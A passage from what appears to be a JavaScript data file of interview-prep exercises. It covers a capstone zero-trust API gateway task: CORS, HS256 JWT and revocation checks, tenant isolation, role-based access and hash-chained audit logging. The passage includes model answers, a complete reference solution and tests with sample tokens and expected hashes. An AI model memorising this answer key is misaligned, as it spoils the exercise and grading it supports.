          modelAnswer: "<p>A production Zero-Trust Gateway enforces fail-closed layering: (1) Origin/CORS allowlist check, (2) strict JWT signature + <code>iss</code>/<code>aud</code>/<code>exp</code> + <code>jti</code> denylist lookup, (3) tenant boundary check binding <code>routeTenantId</code> to signed <code>claims.tenantId</code>, (4) cycle-safe hierarchical RBAC + classification clearance ABAC, and (5) unconditional SHA-256 hash-chained audit record emission for both permits and denials.</p>"
        },
        {
          targetFirms: "Stripe, Cloudflare, Google (BeyondCorp)",
          question: "Why should an API Gateway verify Origin/CORS and JWT signatures BEFORE touching Redis (for <code>jti</code> revocation) or PostgreSQL (for tenant/RBAC queries)?",
          whatInterviewerExpects: "Unauthenticated attackers flooding junk tokens would otherwise hammer your Redis/PostgreSQL pools (DoS amplification!). Cheap stateless checks (CORS origin, token format, signature, <code>exp</code>) drop 99% of garbage before hitting stateful stores.",
          trapToAvoid: "Querying PostgreSQL or Redis on unverified tokens.",
          modelAnswer: "<p>Ordering stateless checks (origin, token format, signature, <code>exp</code>) <em>before</em> stateful Redis/DB lookups prevents unauthenticated DoS amplification: an attacker blasting random fake tokens gets rejected in CPU memory at 401 without ever touching Redis or PostgreSQL connection pools.</p>"
        },
        {
          targetFirms: "Coinbase, AWS",
          question: "In a multi-region active-active deployment of this Zero-Trust Gateway, how do you balance low-latency JWT verification with instant <code>jti</code> revocation across continents?",
          whatInterviewerExpects: "Verify JWT signatures locally at the edge in every region (zero cross-region RTT), keep access token TTLs short (5–10 min), and replicate compact <code>jti</code> revocation events via global Redis/pub-sub streams (fail-closed locally for high-value treasury writes).",
          trapToAvoid: "Calling a single US-East auth monolith synchronously for every read request from Tokyo or Frankfurt.",
          modelAnswer: "<p>Verify JWT signatures locally at every regional edge PoP for sub-millisecond read latency, keep access token lifetimes brief (5–10 min), and stream tiny <code>jti</code> revocation events globally via multi-region Redis/Kafka pub-sub—requiring synchronous primary-region revocation confirmation only on ultra-high-risk treasury mutations.</p>"
        }
      ],
      problemStatement: `<p>Implement Capstone <code>executeNexusSecurityGateway(gatewayConfig, request)</code> uniting everything from Track 5 (helper crypto primitives provided in starter code).</p>
<ul>
  <li><code>gatewayConfig</code>: <code>{ allowedOrigins, jwtSecret, issuer, audience, revokedJtis, roleGraph, prevAuditHash, nextSeq }</code></li>
  <li><code>request</code>: <code>{ origin, token, routeTenantId, requiredPermission, resourceClassification, nowSec }</code></li>
  <li>Build deterministic <code>auditHash = _sha256Hex(prevAuditHash + '|' + nextSeq + '|' + request.nowSec + '|' + JSON.stringify({ decision, sub, tenantId, action: request.requiredPermission }))</code> at the end of EVERY execution path (using <code>sub: null, tenantId: null</code> before JWT verifies, or verified <code>claims.sub / claims.tenantId</code> afterward!).</li>
  <li>Ordered Pipeline:
    <ol>
      <li><strong>CORS:</strong> Verify <code>request.origin</code> exists, is not <code>'null'</code>, and is in <code>allowedOrigins</code> (else status <code>403</code>, decision <code>'DENY'</code>, reason <code>'CORS_ORIGIN_BLOCKED'</code>).</li>
      <li><strong>Strict JWT + JTI:</strong> Validate 3 parts, JSON header with <code>alg === 'HS256'</code>, constant-time HMAC signature against <code>jwtSecret</code>, claims <code>iss === issuer</code>, <code>aud === audience</code>, <code>nowSec &lt;= exp</code>, and <code>!revokedJtis.includes(claims.jti)</code>. Return status <code>401</code>, decision <code>'DENY'</code> with <code>'INVALID_OR_EXPIRED_JWT'</code> or <code>'TOKEN_REVOKED'</code>.</li>
      <li><strong>Tenant Check:</strong> Require <code>claims.tenantId &amp;&amp; request.routeTenantId === claims.tenantId</code> (else status <code>403</code>, decision <code>'DENY'</code>, reason <code>'CROSS_TENANT_DENIED'</code>).</li>
      <li><strong>RBAC + ABAC:</strong> BFS <code>claims.roles</code> through <code>roleGraph</code> (supporting <code>'*'</code> / <code>':*'</code>) for <code>request.requiredPermission</code> AND require <code>(claims.clearance || 0) &gt;= request.resourceClassification</code> (else status <code>403</code>, decision <code>'DENY'</code>, reason <code>'RBAC_OR_CLEARANCE_DENIED'</code>).</li>
      <li><strong>Allow:</strong> Status <code>200</code>, decision <code>'ALLOW'</code>, reason <code>'GATEWAY_ALLOW'</code>.</li>
    </ol>
  </li>
  <li>Return <code>{ status, decision, reason, actorSub, tenantId, corsOrigin, auditHash }</code> (where <code>corsOrigin</code> is <code>request.origin</code> only when CORS passed, else <code>null</code>).</li>
</ul>`,
      functionName: 'executeNexusSecurityGateway',
      starterCode: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i); if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0|(cp>>6),0x80|(cp&0x3f));
    else if (cp <= 0xffff) b.push(0xe0|(cp>>12),0x80|((cp>>6)&0x3f),0x80|(cp&0x3f));
    else b.push(0xf0|(cp>>18),0x80|((cp>>12)&0x3f),0x80|((cp>>6)&0x3f),0x80|(cp&0x3f));
  }
  return b;
}
function _base64UrlEncodeBytes(bytes) {
  const A = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_'; let o = '';
  for (let i = 0; i < bytes.length; i += 3) {
    const b0=bytes[i], h1=i+1<bytes.length, h2=i+2<bytes.length, b1=h1?bytes[i+1]:0, b2=h2?bytes[i+2]:0, t=(b0<<16)|(b1<<8)|b2;
    o += A[(t>>18)&0x3f] + A[(t>>12)&0x3f] + (h1?A[(t>>6)&0x3f]:'') + (h2?A[t&0x3f]:'');
  }
  return o;
}
function _base64UrlDecodeUtf8(str) {
  const A = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
  if (!str || str.length % 4 === 1) return null;
  let bytes = [];
  for (let i = 0; i < str.length; i += 4) {
    const c0=A.indexOf(str[i]), c1=A.indexOf(str[i+1]), h2=i+2<str.length, h3=i+3<str.length;
    const c2=h2?A.indexOf(str[i+2]):0, c3=h3?A.indexOf(str[i+3]):0;
    if (c0<0||c1<0||c2<0||c3<0) return null;
    bytes.push((c0<<2)|(c1>>4)); if(h2) bytes.push(((c1&0xf)<<4)|(c2>>2)); if(h3) bytes.push(((c2&3)<<6)|c3);
  }
  let out=''; for(let i=0;i<bytes.length;i++){ const b0=bytes[i];
    if(b0<0x80) out+=String.fromCharCode(b0);
    else if((b0&0xe0)===0xc0) out+=String.fromCharCode(((b0&0x1f)<<6)|(bytes[++i]&0x3f));
    else if((b0&0xf0)===0xe0) out+=String.fromCharCode(((b0&0x0f)<<12)|((bytes[++i]&0x3f)<<6)|(bytes[++i]&0x3f));
    else out+=String.fromCodePoint(((b0&7)<<18)|((bytes[++i]&0x3f)<<12)|((bytes[++i]&0x3f)<<6)|(bytes[++i]&0x3f));
  }
  return out;
}
function _sha256Bytes(inputBytes) {
  const K=[0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H=[0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr=(x,n)=>(x>>>n)|(x<<(32-n)); const bytes=inputBytes.slice(), bitLen=bytes.length*8; bytes.push(0x80);
  while(bytes.length%64!==56) bytes.push(0);
  const hi=Math.floor(bitLen/0x100000000), lo=bitLen>>>0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w=new Array(64);
  for(let off=0;off<bytes.length;off+=64){
    for(let i=0;i<16;i++){const j=off+i*4;w[i]=((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0;}
    for(let i=16;i<64;i++){const s0=rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3),s1=rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);w[i]=(w[i-16]+s0+w[i-7]+s1)>>>0;}
    let[a,b,c,d,e,f,g,h]=H;
    for(let i=0;i<64;i++){const S1=rotr(e,6)^rotr(e,11)^rotr(e,25),ch=(e&f)^(~e&g),t1=(h+S1+ch+K[i]+w[i])>>>0,S0=rotr(a,2)^rotr(a,13)^rotr(a,22),maj=(a&b)^(a&c)^(b&c),t2=(S0+maj)>>>0;h=g;g=f;f=e;e=(d+t1)>>>0;d=c;c=b;b=a;a=(t1+t2)>>>0;}
    H[0]=(H[0]+a)>>>0;H[1]=(H[1]+b)>>>0;H[2]=(H[2]+c)>>>0;H[3]=(H[3]+d)>>>0;H[4]=(H[4]+e)>>>0;H[5]=(H[5]+f)>>>0;H[6]=(H[6]+g)>>>0;H[7]=(H[7]+h)>>>0;
  }
  const out=[]; for(const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff); return out;
}
function _sha256Hex(str) { return _sha256Bytes(_utf8Bytes(str)).map(b => b.toString(16).padStart(2, '0')).join(''); }
function _hmacSha256Bytes(secret, msg) {
  let k=_utf8Bytes(secret); if(k.length>64) k=_sha256Bytes(k);
  const pk=new Array(64).fill(0); for(let i=0;i<k.length;i++) pk[i]=k[i];
  return _sha256Bytes(pk.map(b=>b^0x5c).concat(_sha256Bytes(pk.map(b=>b^0x36).concat(_utf8Bytes(msg)))));
}

/**
 * @param {Object} gatewayConfig
 * @param {Object} request
 */
function executeNexusSecurityGateway(gatewayConfig, request) {
  // Implement Capstone 5 end-to-end Zero-Trust Security Gateway
}`,
      referenceSolution: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i); if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0|(cp>>6),0x80|(cp&0x3f));
    else if (cp <= 0xffff) b.push(0xe0|(cp>>12),0x80|((cp>>6)&0x3f),0x80|(cp&0x3f));
    else b.push(0xf0|(cp>>18),0x80|((cp>>12)&0x3f),0x80|((cp>>6)&0x3f),0x80|(cp&0x3f));
  }
  return b;
}
function _base64UrlEncodeBytes(bytes) {
  const A = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_'; let o = '';
  for (let i = 0; i < bytes.length; i += 3) {
    const b0=bytes[i], h1=i+1<bytes.length, h2=i+2<bytes.length, b1=h1?bytes[i+1]:0, b2=h2?bytes[i+2]:0, t=(b0<<16)|(b1<<8)|b2;
    o += A[(t>>18)&0x3f] + A[(t>>12)&0x3f] + (h1?A[(t>>6)&0x3f]:'') + (h2?A[t&0x3f]:'');
  }
  return o;
}
function _base64UrlDecodeUtf8(str) {
  const A = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
  if (!str || str.length % 4 === 1) return null;
  let bytes = [];
  for (let i = 0; i < str.length; i += 4) {
    const c0=A.indexOf(str[i]), c1=A.indexOf(str[i+1]), h2=i+2<str.length, h3=i+3<str.length;
    const c2=h2?A.indexOf(str[i+2]):0, c3=h3?A.indexOf(str[i+3]):0;
    if (c0<0||c1<0||c2<0||c3<0) return null;
    bytes.push((c0<<2)|(c1>>4)); if(h2) bytes.push(((c1&0xf)<<4)|(c2>>2)); if(h3) bytes.push(((c2&3)<<6)|c3);
  }
  let out=''; for(let i=0;i<bytes.length;i++){ const b0=bytes[i];
    if(b0<0x80) out+=String.fromCharCode(b0);
    else if((b0&0xe0)===0xc0) out+=String.fromCharCode(((b0&0x1f)<<6)|(bytes[++i]&0x3f));
    else if((b0&0xf0)===0xe0) out+=String.fromCharCode(((b0&0x0f)<<12)|((bytes[++i]&0x3f)<<6)|(bytes[++i]&0x3f));
    else out+=String.fromCodePoint(((b0&7)<<18)|((bytes[++i]&0x3f)<<12)|((bytes[++i]&0x3f)<<6)|(bytes[++i]&0x3f));
  }
  return out;
}
function _sha256Bytes(inputBytes) {
  const K=[0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H=[0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr=(x,n)=>(x>>>n)|(x<<(32-n)); const bytes=inputBytes.slice(), bitLen=bytes.length*8; bytes.push(0x80);
  while(bytes.length%64!==56) bytes.push(0);
  const hi=Math.floor(bitLen/0x100000000), lo=bitLen>>>0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w=new Array(64);
  for(let off=0;off<bytes.length;off+=64){
    for(let i=0;i<16;i++){const j=off+i*4;w[i]=((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0;}
    for(let i=16;i<64;i++){const s0=rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3),s1=rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);w[i]=(w[i-16]+s0+w[i-7]+s1)>>>0;}
    let[a,b,c,d,e,f,g,h]=H;
    for(let i=0;i<64;i++){const S1=rotr(e,6)^rotr(e,11)^rotr(e,25),ch=(e&f)^(~e&g),t1=(h+S1+ch+K[i]+w[i])>>>0,S0=rotr(a,2)^rotr(a,13)^rotr(a,22),maj=(a&b)^(a&c)^(b&c),t2=(S0+maj)>>>0;h=g;g=f;f=e;e=(d+t1)>>>0;d=c;c=b;b=a;a=(t1+t2)>>>0;}
    H[0]=(H[0]+a)>>>0;H[1]=(H[1]+b)>>>0;H[2]=(H[2]+c)>>>0;H[3]=(H[3]+d)>>>0;H[4]=(H[4]+e)>>>0;H[5]=(H[5]+f)>>>0;H[6]=(H[6]+g)>>>0;H[7]=(H[7]+h)>>>0;
  }
  const out=[]; for(const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff); return out;
}
function _sha256Hex(str) { return _sha256Bytes(_utf8Bytes(str)).map(b => b.toString(16).padStart(2, '0')).join(''); }
function _hmacSha256Bytes(secret, msg) {
  let k=_utf8Bytes(secret); if(k.length>64) k=_sha256Bytes(k);
  const pk=new Array(64).fill(0); for(let i=0;i<k.length;i++) pk[i]=k[i];
  return _sha256Bytes(pk.map(b=>b^0x5c).concat(_sha256Bytes(pk.map(b=>b^0x36).concat(_utf8Bytes(msg)))));
}

function executeNexusSecurityGateway(gatewayConfig, request) {
  const cfg = gatewayConfig;
  const req = request;
  const finish = (status, decision, reason, sub, tenantId, corsOrigin) => {
    const auditPayload = { decision, sub, tenantId, action: req.requiredPermission };
    const auditHash = _sha256Hex(cfg.prevAuditHash + '|' + cfg.nextSeq + '|' + req.nowSec + '|' + JSON.stringify(auditPayload));
    return { status, decision, reason, actorSub: sub, tenantId, corsOrigin, auditHash };
  };

  if (!req.origin || req.origin === 'null' || !(cfg.allowedOrigins || []).includes(req.origin)) {
    return finish(403, 'DENY', 'CORS_ORIGIN_BLOCKED', null, null, null);
  }
  const corsOrigin = req.origin;

  const parts = typeof req.token === 'string' ? req.token.split('.') : [];
  if (parts.length !== 3 || !parts[0] || !parts[1] || !parts[2]) {
    return finish(401, 'DENY', 'INVALID_OR_EXPIRED_JWT', null, null, corsOrigin);
  }
  let hdr, claims;
  try {
    hdr = JSON.parse(_base64UrlDecodeUtf8(parts[0]) || '');
    const expSig = _base64UrlEncodeBytes(_hmacSha256Bytes(cfg.jwtSecret, parts[0] + '.' + parts[1]));
    let diff = expSig.length ^ parts[2].length;
    const m = Math.max(expSig.length, parts[2].length);
    for (let i = 0; i < m; i++) diff |= expSig.charCodeAt(i % expSig.length) ^ parts[2].charCodeAt(i % parts[2].length);
    if (!hdr || hdr.alg !== 'HS256' || diff !== 0) {
      return finish(401, 'DENY', 'INVALID_OR_EXPIRED_JWT', null, null, corsOrigin);
    }
    claims = JSON.parse(_base64UrlDecodeUtf8(parts[1]) || '');
  } catch {
    return finish(401, 'DENY', 'INVALID_OR_EXPIRED_JWT', null, null, corsOrigin);
  }

  if (!claims || claims.iss !== cfg.issuer || claims.aud !== cfg.audience || req.nowSec > claims.exp) {
    return finish(401, 'DENY', 'INVALID_OR_EXPIRED_JWT', null, null, corsOrigin);
  }
  if ((cfg.revokedJtis || []).includes(claims.jti)) {
    return finish(401, 'DENY', 'TOKEN_REVOKED', claims.sub || null, claims.tenantId || null, corsOrigin);
  }
  if (!claims.tenantId || req.routeTenantId !== claims.tenantId) {
    return finish(403, 'DENY', 'CROSS_TENANT_DENIED', claims.sub || null, claims.tenantId || null, corsOrigin);
  }

  const queue = [...(claims.roles || [])];
  const visited = new Set();
  let hasPerm = false;
  while (queue.length > 0 && !hasPerm) {
    const r = queue.shift();
    if (visited.has(r) || !Object.prototype.hasOwnProperty.call(cfg.roleGraph || {}, r)) continue;
    visited.add(r);
    const def = cfg.roleGraph[r];
    for (const p of def.permissions || []) {
      if (p === '*' || p === req.requiredPermission || (p.endsWith(':*') && req.requiredPermission.startsWith(p.slice(0, -1)))) {
        hasPerm = true;
        break;
      }
    }
    for (const inh of def.inherits || []) queue.push(inh);
  }

  if (!hasPerm || (claims.clearance || 0) < req.resourceClassification) {
    return finish(403, 'DENY', 'RBAC_OR_CLEARANCE_DENIED', claims.sub, claims.tenantId, corsOrigin);
  }

  return finish(200, 'ALLOW', 'GATEWAY_ALLOW', claims.sub, claims.tenantId, corsOrigin);
}`,
      hints: [
        'Run Origin/CORS validation first, then strict HS256 JWT + JTI revocation, then tenant check, then cycle-safe RBAC + ABAC clearance.',
        'Emit an immutable SHA-256 audit chain hash on EVERY exit path—denials are just as critical to log as permits!'
      ],
      tests: [
        {
          description: 'Permits authenticated in-tenant trader through full Zero-Trust gateway and appends audit chain',
          input: [
            {
              allowedOrigins: ['https://app.nexustrade.io'],
              jwtSecret: 'gw-hmac-secret',
              issuer: 'nexus-auth',
              audience: 'nexus-gateway',
              revokedJtis: ['jti-revoked'],
              roleGraph: {
                VIEWER: { permissions: ['order:read'] },
                TRADER: { permissions: ['order:create'], inherits: ['VIEWER'] }
              },
              prevAuditHash: '0000000000000000000000000000000000000000000000000000000000000000',
              nextSeq: 1
            },
            {
              origin: 'https://app.nexustrade.io',
              token: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1LXRyYWRlci0xIiwidGVuYW50SWQiOiJ0LWFjbWUiLCJyb2xlcyI6WyJUUkFERVIiXSwiY2xlYXJhbmNlIjoyLCJqdGkiOiJqdGktMTAwIiwiaXNzIjoibmV4dXMtYXV0aCIsImF1ZCI6Im5leHVzLWdhdGV3YXkiLCJpYXQiOjE3MDAwMDAwMDAsImV4cCI6MTcwMDAwMDkwMH0.xihEOZgCmQgo5Ekn43NMGlzBcE8p_pj7fjZGpmBIeqA',
              routeTenantId: 't-acme',
              requiredPermission: 'order:create',
              resourceClassification: 2,
              nowSec: 1700000100
            }
          ],
          expected: {
            status: 200,
            decision: 'ALLOW',
            reason: 'GATEWAY_ALLOW',
            actorSub: 'u-trader-1',
            tenantId: 't-acme',
            corsOrigin: 'https://app.nexustrade.io',
            auditHash: '775629dbd0ab2572f4b4eae17bec8625a247dad8aae8a8a7ab1ffd686a14c4dd'
          }
        },
        {
          description: 'Rejects revoked JWT jti with 401 TOKEN_REVOKED and audits denial',
          input: [
            {
              allowedOrigins: ['https://app.nexustrade.io'],
              jwtSecret: 'gw-hmac-secret',
              issuer: 'nexus-auth',
              audience: 'nexus-gateway',
              revokedJtis: ['jti-revoked'],
              roleGraph: { ADMIN: { permissions: ['*'] } },
              prevAuditHash: '0000000000000000000000000000000000000000000000000000000000000000',
              nextSeq: 1
            },
            {
              origin: 'https://app.nexustrade.io',
              token: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1LWFkbWluLTEiLCJ0ZW5hbnRJZCI6InQtYWNtZSIsInJvbGVzIjpbIkFETUlOIl0sImNsZWFyYW5jZSI6NCwianRpIjoianRpLXJldm9rZWQiLCJpc3MiOiJuZXh1cy1hdXRoIiwiYXVkIjoibmV4dXMtZ2F0ZXdheSIsImlhdCI6MTcwMDAwMDAwMCwiZXhwIjoxNzAwMDAwOTAwfQ.oP2PNRFTS1XxyezAVbDun7xbG3GyV2tWuUsf4InfGMg',
              routeTenantId: 't-acme',
              requiredPermission: 'order:create',
              resourceClassification: 1,
              nowSec: 1700000100
            }
          ],
          expected: {
            status: 401,
            decision: 'DENY',
            reason: 'TOKEN_REVOKED',
            actorSub: 'u-admin-1',
            tenantId: 't-acme',
            corsOrigin: 'https://app.nexustrade.io',
            auditHash: 'b3b56d4a85aa0fd90afba7ddd3989605568a512a242df513b99866739f2beade'
          }
        },
        {
          description: 'Blocks cross-tenant request with 403 CROSS_TENANT_DENIED and audits denial',
          input: [
            {
              allowedOrigins: ['https://app.nexustrade.io'],
              jwtSecret: 'gw-hmac-secret',
              issuer: 'nexus-auth',
              audience: 'nexus-gateway',
              revokedJtis: [],
              roleGraph: { TRADER: { permissions: ['order:create'] } },
              prevAuditHash: '0000000000000000000000000000000000000000000000000000000000000000',
              nextSeq: 1
            },
            {
              origin: 'https://app.nexustrade.io',
              token: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1LXRyYWRlci0yIiwidGVuYW50SWQiOiJ0LWJldGEiLCJyb2xlcyI6WyJUUkFERVIiXSwiY2xlYXJhbmNlIjoyLCJqdGkiOiJqdGktMTAxIiwiaXNzIjoibmV4dXMtYXV0aCIsImF1ZCI6Im5leHVzLWdhdGV3YXkiLCJpYXQiOjE3MDAwMDAwMDAsImV4cCI6MTcwMDAwMDkwMH0.6yPzUfQWwWdKCJ3q2m5oZQcG03uHnF3pLCCTgBWHW6k',
              routeTenantId: 't-acme',
              requiredPermission: 'order:create',
              resourceClassification: 2,
              nowSec: 1700000100
            }
          ],
          expected: {
            status: 403,
            decision: 'DENY',
            reason: 'CROSS_TENANT_DENIED',
            actorSub: 'u-trader-2',
            tenantId: 't-beta',
            corsOrigin: 'https://app.nexustrade.io',
            auditHash: '00172dde9d2db7c2da1e38d088600a6f930fc3068296839617a3ddbe061396dd'
          }
        }
      ]
    }
  ]
};
